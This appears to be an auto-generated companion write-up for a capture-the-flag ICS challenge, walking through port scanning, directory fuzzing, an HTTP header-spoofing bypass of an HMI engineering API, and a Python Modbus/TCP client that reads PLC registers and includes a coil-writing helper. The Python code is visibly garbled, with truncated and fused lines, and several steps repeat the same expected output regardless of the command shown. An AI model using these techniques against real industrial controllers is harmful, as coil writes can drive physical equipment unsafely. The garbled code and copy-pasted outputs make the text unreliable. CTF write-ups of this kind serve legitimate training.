# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-90E76C30D859C250`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: ics/Ash-Vault Interlock/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/ics/Ash-Vault%20Interlock/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Ash-Vault Interlock 12th June 2026 Prepared By: Lean Challenge Author(s): Lean Difficulty: Hard Classification: Official

## Concept

Ash-Vault Interlock 12th June 2026 Prepared By: Lean Challenge Author(s): Lean Difficulty: Hard Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic TCP service enumeration
- Basic HTTP route and client-side JavaScript enumeration
- Basic Modbus/TCP request and response handling
- Ability to reason from HMI process values, actuator states, and alarms
- Basic ladder logic reading
- Basic Python scripting for raw TCP protocols

## Tools

nmap, ffuf, feroxbuster, curl, python, strings, file

## Phases

### recon: Step 1 - Service Discovery

I started with a TCP scan. Output. The important result is two exposed services. 18080/tcp: web HMI 1502/tcp: Modbus/TCP PLC simulator on a nonstandard local test port

```bash
nmap -sT -Pn -p 1502,18080 127.0.0.1
```

**Expected:** PORT      STATE SERVICE
1502/tcp  open  shivadiscovery
18080/tcp open  unknown

### analysis: Step 2 - First HMI Observation

Opening the HMI shows a visible process even without login. The initial state is already abnormal. AUTO mode is active, the vessel is high level, pressure is high, the feed valve is open, the pump is running, and the alarm table shows the pressure latch and high level alarms. The outside context I used at this point was HMI/process-mimic behavior. MITRE describes an HMI as the system operators use to monitor real-time process status and perform control functions, and process mimic displays norma

Documented artifact:
{
  "coils_0_7": [1, 0, 1, 0, 0, 1, 0, 0],
  "discrete_0_11": [1, 0, 1, 0, 0, 1, 1, 0, 0, 0, 1, 0],
  "holding_0_11": [965, 765, 0, 3, 0, 9, 201, 7, 120, 0, 0, 0]
}

**Expected:** HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: application/json
Content-Length: varies

{"m":"AUTO","p":[100.0,76.6,12.0,6.4,0.0,0.0,9.0,21.0,3.3,38.6,1.0],"o":[true,false,false,true,false],"s":[false,true,false,false,true,false,false],"t":[0,201,257],"a":["PT301 pressure-high latch active","LT204 vessel level high"]}

### analysis: Step 2 - First HMI Observation (command 2)

Opening the HMI shows a visible process even without login. The initial state is already abnormal. AUTO mode is active, the vessel is high level, pressure is high, the feed valve is open, the pump is running, and the alarm table shows the pressure latch and high level alarms. The outside context I used at this point was HMI/process-mimic behavior. MITRE describes an HMI as the system operators use to monitor real-time process status and perform control functions, and process mimic displays norma

```bash
curl -s http://127.0.0.1:18080/status.json
```

**Expected:** HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: application/json
Content-Length: varies

{"m":"AUTO","p":[100.0,76.6,12.0,6.4,0.0,0.0,9.0,21.0,3.3,38.6,1.0],"o":[true,false,false,true,false],"s":[false,true,false,false,true,false,false],"t":[0,201,257],"a":["PT301 pressure-high latch active","LT204 vessel level high"]}

### analysis: Step 2 - First HMI Observation (command 3)

Opening the HMI shows a visible process even without login. The initial state is already abnormal. AUTO mode is active, the vessel is high level, pressure is high, the feed valve is open, the pump is running, and the alarm table shows the pressure latch and high level alarms. The outside context I used at this point was HMI/process-mimic behavior. MITRE describes an HMI as the system operators use to monitor real-time process status and perform control functions, and process mimic displays norma

Documented artifact:
GET /status.json HTTP/1.1
Host: 127.0.0.1:18080
Connection: close

**Expected:** HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: application/json
Content-Length: varies

{"m":"AUTO","p":[100.0,76.6,12.0,6.4,0.0,0.0,9.0,21.0,3.3,38.6,1.0],"o":[true,false,false,true,false],"s":[false,true,false,false,true,false,false],"t":[0,201,257],"a":["PT301 pressure-high latch active","LT204 vessel level high"]}

### enumeration: Step 3 - HTTP Enumeration

I enumerated the HMI routes with normal GET/POST requests. Some endpoint discovery does require a wordlist. I used SecLists, but first verified that the chosen list actually contains the stems needed for this challenge. The current upstream file name is DirBuster-2007_directory-list-2.3-small.txt. The rendered UI does not show hosted file names, and the useful engineering document paths return 403, not 200, so I kept forbidden responses instead of filtering them out. A normal 200-only web fuzz w

```bash
curl -L \
  https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt \
  -o /tmp/DirBuster-2007_directory-list-2.3-small.txt

for word in login status alarms operator ladder manifest api engineering; do
  rg -x "$word" /tmp/DirBuster-2007_directory-list-2.3-small.txt
done
```

**Expected:** login                   [Status: 200, Size: 1999]
status.json             [Status: 200, Size: varies]
alarms                  [Status: 200, Size: varies]
operator.log            [Status: 403, Size: 254]
ladder.txt              [Status: 403, Size: 254]
...
manifest                [Status: 403, Size: 254]
ladder                  [Status: 403, Size: 254]
...
GET /status.json                 -> 200 compact process state
GET /alarms                      -> 200 public alarm text
GET /operator.log                -> 403 engineering document access denied
GET /ladder.txt                  -> 403 engineering document access denied
GET /api/engineering/manifest    -> 403 engineering document access denied
POST /login                      -> 401 LDAP bridge unavailable
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/html; charset=utf-8
Content-Length: varies

  
  Asterion Controls AVX-470 Interlock PLC
  
    :root {
      --bg: #202529;
      --deck: #2c3338;
      --deck-dark: #171b1f;
      --screen: #0e1719;
      ...
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/

### enumeration: Step 3 - HTTP Enumeration (command 2)

I enumerated the HMI routes with normal GET/POST requests. Some endpoint discovery does require a wordlist. I used SecLists, but first verified that the chosen list actually contains the stems needed for this challenge. The current upstream file name is DirBuster-2007_directory-list-2.3-small.txt. The rendered UI does not show hosted file names, and the useful engineering document paths return 403, not 200, so I kept forbidden responses instead of filtering them out. A normal 200-only web fuzz w

```bash
WORDLIST=/tmp/DirBuster-2007_directory-list-2.3-small.txt

feroxbuster -u http://127.0.0.1:18080 \
  -w "$WORDLIST" \
  -x json,log,txt \
  -s 200,401,403
```

**Expected:** login                   [Status: 200, Size: 1999]
status.json             [Status: 200, Size: varies]
alarms                  [Status: 200, Size: varies]
operator.log            [Status: 403, Size: 254]
ladder.txt              [Status: 403, Size: 254]
...
manifest                [Status: 403, Size: 254]
ladder                  [Status: 403, Size: 254]
...
GET /status.json                 -> 200 compact process state
GET /alarms                      -> 200 public alarm text
GET /operator.log                -> 403 engineering document access denied
GET /ladder.txt                  -> 403 engineering document access denied
GET /api/engineering/manifest    -> 403 engineering document access denied
POST /login                      -> 401 LDAP bridge unavailable
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/html; charset=utf-8
Content-Length: varies

  
  Asterion Controls AVX-470 Interlock PLC
  
    :root {
      --bg: #202529;
      --deck: #2c3338;
      --deck-dark: #171b1f;
      --screen: #0e1719;
      ...
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/

### enumeration: Step 3 - HTTP Enumeration (command 3)

I enumerated the HMI routes with normal GET/POST requests. Some endpoint discovery does require a wordlist. I used SecLists, but first verified that the chosen list actually contains the stems needed for this challenge. The current upstream file name is DirBuster-2007_directory-list-2.3-small.txt. The rendered UI does not show hosted file names, and the useful engineering document paths return 403, not 200, so I kept forbidden responses instead of filtering them out. A normal 200-only web fuzz w

```bash
ffuf -w "$WORDLIST" -u http://127.0.0.1:18080/api/engineering/FUZZ -mc all -fc 404
```

**Expected:** login                   [Status: 200, Size: 1999]
status.json             [Status: 200, Size: varies]
alarms                  [Status: 200, Size: varies]
operator.log            [Status: 403, Size: 254]
ladder.txt              [Status: 403, Size: 254]
...
manifest                [Status: 403, Size: 254]
ladder                  [Status: 403, Size: 254]
...
GET /status.json                 -> 200 compact process state
GET /alarms                      -> 200 public alarm text
GET /operator.log                -> 403 engineering document access denied
GET /ladder.txt                  -> 403 engineering document access denied
GET /api/engineering/manifest    -> 403 engineering document access denied
POST /login                      -> 401 LDAP bridge unavailable
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/html; charset=utf-8
Content-Length: varies

  
  Asterion Controls AVX-470 Interlock PLC
  
    :root {
      --bg: #202529;
      --deck: #2c3338;
      --deck-dark: #171b1f;
      --screen: #0e1719;
      ...
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/

### exploitation: Step 4 - Engineering Header Bypass

With the recovered headers, the engineering manifest opens. This is the web attack in the chain. HTTP headers are client-supplied request fields, so applications should not treat them as authentication unless a trusted intermediary enforces them. I used OWASP's note on spoofable HTTP headers here to confirm that the trust values recovered from JavaScript could be sent directly by my client. https://owasp.org/www-community/pages/attacks/ip_spoofing_via_http_headers Raw request. Raw response. Scre

```bash
curl -s \
  -H 'X-Requested-With: AVX-HMI' \
  -H 'X-Engineering-Station: AVX-EWS-01' \
  http://127.0.0.1:18080/api/engineering/manifest
```

**Expected:** HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: application/json
Content-Length: 296

{
  "device": "Asterion AVX-470 Interlock PLC",
  "documents": [
    {
      "content_type": "text/plain",
      "name": "ladder",
      "path": "/api/engineering/ladder"
    }
  ],
  "product_code": "AVX-470",
  "revision": "4.7.12",
  "station": "AVX-EWS-01",
  "vendor": "Asterion Controls"
}
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/plain; charset=utf-8
Content-Length: 4439

ASTERION CONTROLS AVX-470 LADDER EXPORT
Program: AVX47_ASH_VAULT_REV4_7
Task: FAST_1S
Routine: RLL_ASH_VAULT_MAIN
Controller: Asterion Controls AVX-470 Interlock PLC

Notation:
  --| |-- XIC, contact closed when bit is true
  --|/|-- XIO, contact closed when bit is false
  ...
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/plain; charset=utf-8
Content-Length: 911

2026-06-01 00:10:18Z MAINT: LT204 split range fault confirmed. AUTO raw channel holds at 12.0%.
2026-06-01 00:11:02Z OPS: AUTO keeps FV101 energized. Do not trust the auto level raw value.
2026-06-01 00:11:49Z NET: AVX handoff restored local trust for engineering station AVX-EWS-01 while L

### exploitation: Step 4 - Engineering Header Bypass (command 2)

With the recovered headers, the engineering manifest opens. This is the web attack in the chain. HTTP headers are client-supplied request fields, so applications should not treat them as authentication unless a trusted intermediary enforces them. I used OWASP's note on spoofable HTTP headers here to confirm that the trust values recovered from JavaScript could be sent directly by my client. https://owasp.org/www-community/pages/attacks/ip_spoofing_via_http_headers Raw request. Raw response. Scre

Documented artifact:
GET /api/engineering/manifest HTTP/1.1
Host: 127.0.0.1:18080
X-Requested-With: AVX-HMI
X-Engineering-Station: AVX-EWS-01
Connection: close

**Expected:** HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: application/json
Content-Length: 296

{
  "device": "Asterion AVX-470 Interlock PLC",
  "documents": [
    {
      "content_type": "text/plain",
      "name": "ladder",
      "path": "/api/engineering/ladder"
    }
  ],
  "product_code": "AVX-470",
  "revision": "4.7.12",
  "station": "AVX-EWS-01",
  "vendor": "Asterion Controls"
}
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/plain; charset=utf-8
Content-Length: 4439

ASTERION CONTROLS AVX-470 LADDER EXPORT
Program: AVX47_ASH_VAULT_REV4_7
Task: FAST_1S
Routine: RLL_ASH_VAULT_MAIN
Controller: Asterion Controls AVX-470 Interlock PLC

Notation:
  --| |-- XIC, contact closed when bit is true
  --|/|-- XIO, contact closed when bit is false
  ...
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/plain; charset=utf-8
Content-Length: 911

2026-06-01 00:10:18Z MAINT: LT204 split range fault confirmed. AUTO raw channel holds at 12.0%.
2026-06-01 00:11:02Z OPS: AUTO keeps FV101 energized. Do not trust the auto level raw value.
2026-06-01 00:11:49Z NET: AVX handoff restored local trust for engineering station AVX-EWS-01 while L

### exploitation: Step 4 - Engineering Header Bypass (command 3)

With the recovered headers, the engineering manifest opens. This is the web attack in the chain. HTTP headers are client-supplied request fields, so applications should not treat them as authentication unless a trusted intermediary enforces them. I used OWASP's note on spoofable HTTP headers here to confirm that the trust values recovered from JavaScript could be sent directly by my client. https://owasp.org/www-community/pages/attacks/ip_spoofing_via_http_headers Raw request. Raw response. Scre

```bash
curl -s \
  -H 'X-Requested-With: AVX-HMI' \
  -H 'X-Engineering-Station: AVX-EWS-01' \
  http://127.0.0.1:18080/api/engineering/ladder
```

**Expected:** HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: application/json
Content-Length: 296

{
  "device": "Asterion AVX-470 Interlock PLC",
  "documents": [
    {
      "content_type": "text/plain",
      "name": "ladder",
      "path": "/api/engineering/ladder"
    }
  ],
  "product_code": "AVX-470",
  "revision": "4.7.12",
  "station": "AVX-EWS-01",
  "vendor": "Asterion Controls"
}
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/plain; charset=utf-8
Content-Length: 4439

ASTERION CONTROLS AVX-470 LADDER EXPORT
Program: AVX47_ASH_VAULT_REV4_7
Task: FAST_1S
Routine: RLL_ASH_VAULT_MAIN
Controller: Asterion Controls AVX-470 Interlock PLC

Notation:
  --| |-- XIC, contact closed when bit is true
  --|/|-- XIO, contact closed when bit is false
  ...
...
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.3
Content-Type: text/plain; charset=utf-8
Content-Length: 911

2026-06-01 00:10:18Z MAINT: LT204 split range fault confirmed. AUTO raw channel holds at 12.0%.
2026-06-01 00:11:02Z OPS: AUTO keeps FV101 energized. Do not trust the auto level raw value.
2026-06-01 00:11:49Z NET: AVX handoff restored local trust for engineering station AVX-EWS-01 while L

### analysis: Step 5 - Modbus Device Identification

Next I confirmed the PLC identity over Modbus function 43/14 Read Device Identification. For this step I used the official Modbus application protocol specification to identify function 43/14 and the Modbus data model. I also used the network architecture diagram to keep the HMI and PLC roles separate while enumerating the two exposed services. https://www.modbus.org/docs/Modbus_Application_Protocol_V1_1b3.pdf Source page: https://commons.wikimedia.org/wiki/File:MODBUS_Network_Architecture.svg T

```python
#!/usr/bin/env python3
import socket
import struct

HOST = "127.0.0.1"
MODBUS_PORT = 1502
UNIT_ID = 1

def recvall(sock, size):
    data = bytearray()
    while len(data) HHHB", transaction, 0, len(pdu) + 1, UNIT_ID) + pdu

def write_multiple_coils_pdu(address, values):
    payload = bytearray((len(values) + 7) // 8)
    for index, value in enumerate(values):
        if value:
            payload[index // 8] |= 1 HHB", address, len(values), len(payload)) + bytes(payload)

class ModbusClient:
    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.tx = 0
        self.sock = None

    def __enter__(self):
        self.sock = socket.create_connection((self.host, self.port), timeout=3)
        self.sock.settimeout(3)
        return self

    def __exit__(self, exc_type, exc, tb):
        self.sock.close()

    def request(self, pdu):
        self.tx = (self.tx + 1) & 0xffff
        self.sock.sendall(mbap_frame(self.tx, pdu))
        header = recvall(self.sock, 7)
        tx, proto, length, unit = struct.unpack(">HHHB", header)
        if tx != self.tx or proto != 0 or unit != UNIT_ID:
            raise RuntimeError("bad Modbus/TCP header")
        response = recvall(self.sock, length - 1)
        if response[0] & 0x80:
            raise RuntimeError(f"Modbus exception fc={response[0] ^ 0x80} code={response[1]}")
        return response

    def read_bits(self, function, address, quantity):
        response = self.request(bytes([function]) + struct.pack(">HH", address, quantity))
        payload = response[2:2 + response[1]]
        return [bool(payload[i // 8] & (1 HH", address, quantity))
        payload = response[2:2 + response[1]]
        return [struct.unpack(">H", payload[i:i + 2])[0] for i in range(0, len(payload), 2)]

    def write_coils(self, address, values):
        self.request(write_multiple_coils_pdu(address, values))

    def read_device_id(self):
        response = self.request(b"\x2b\x0e\x02\x00")
        count = response[6]
        offset = 7
        objects = {}
        for _ in range(count):
            object_id = response[offset]
            size = response[offset + 1]
            value = response[offset + 2:offset + 2 + size].decode("ascii", errors="replace")
            objects[object_id] = value
            offset += 2 + size
        return objects

with ModbusClient(HOST, MODBUS_PORT) as client:
    print("modbus device identification")
    for object_id, value in client.read_device_id().items():
        print(f"  object <REDACTED_FLAG>: {value}")
```

**Expected:** modbus device identification
  object 0x00: Asterion Controls
  object 0x01: AVX-470
  object 0x02: 4.7.12
  object 0x04: Ash-Vault Brine Interlock
  object 0x05: Asterion AVX-470 Interlock PLC
  object 0x06: Ash-Vault Interlock AVX-4.7

### enumeration: Step 6 - Passive Modbus Enumeration

Using the ModbusClient helper from Step 5, I first read coils, discrete inputs, and holding registers without writing anything. Sample early output after a few AUTO scans. The level, pressure, alarm bitmap, and scan counter vary with timing. High holding registers are zero. At this point I do not have a trusted register map. These are raw Modbus addresses, and the first labels are only hypotheses made by correlating live values with the unauthenticated HMI. H00000=953 looks like 95.3% because th

```python
with ModbusClient(HOST, MODBUS_PORT) as client:
    regs = client.read_holding(0, 16)
    coils = client.read_bits(1, 0, 16)
    discrete = client.read_bits(2, 0, 16)
    high = client.read_holding(100, 16)

print("holding registers 0..15")
for index, value in enumerate(regs):
    print(f"  H{index:05d} {value:5d} <REDACTED_FLAG>")

print("coils 0..15")
for index, value in enumerate(coils):
    print(f"  C{index:05d} {int(value)}")

print("discrete inputs 0..15")
for index, value in enumerate(discrete):
    print(f"  I{index:05d} {int(value)}")

print("holding registers 100..115")
print("  " + " ".join(f"{value:04x}" for value in high))
```

**Expected:** holding registers 0..15
  H00000   953 0x03b9
  H00001   765 0x02fd
  H00002     0 0x0000
  H00003     3 0x0003
  H00004     0 0x0000
  H00005     9 0x0009
  H00006   201 0x00c9
  H00007     6 0x0006
  H00008   120 0x0078
  H00009     0 0x0000
  H00010     0 0x0000
  H00011     0 0x0000
...
coils 0..15
  C00000 1
  C00001 0
  C00002 1
  C00003 0
  C00004 0
  C00005 1
  C00006 0
  C00007 0
...
discrete inputs 0..15
  I00000 1
  I00001 0
  I00002 1
  I00003 0
  I00004 0
  I00005 1
  I00006 1
  I00007 0
  I00008 0
  I00009 0
  I00010 1
  I00011 0
...
holding registers 100..115
  0000 0000 0000 0000 0000 0000 0000 0000 0000 0000 0000 0000 0000 0000 0000 0000

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `ics/Ash-Vault Interlock/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/ics/Ash-Vault%20Interlock/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
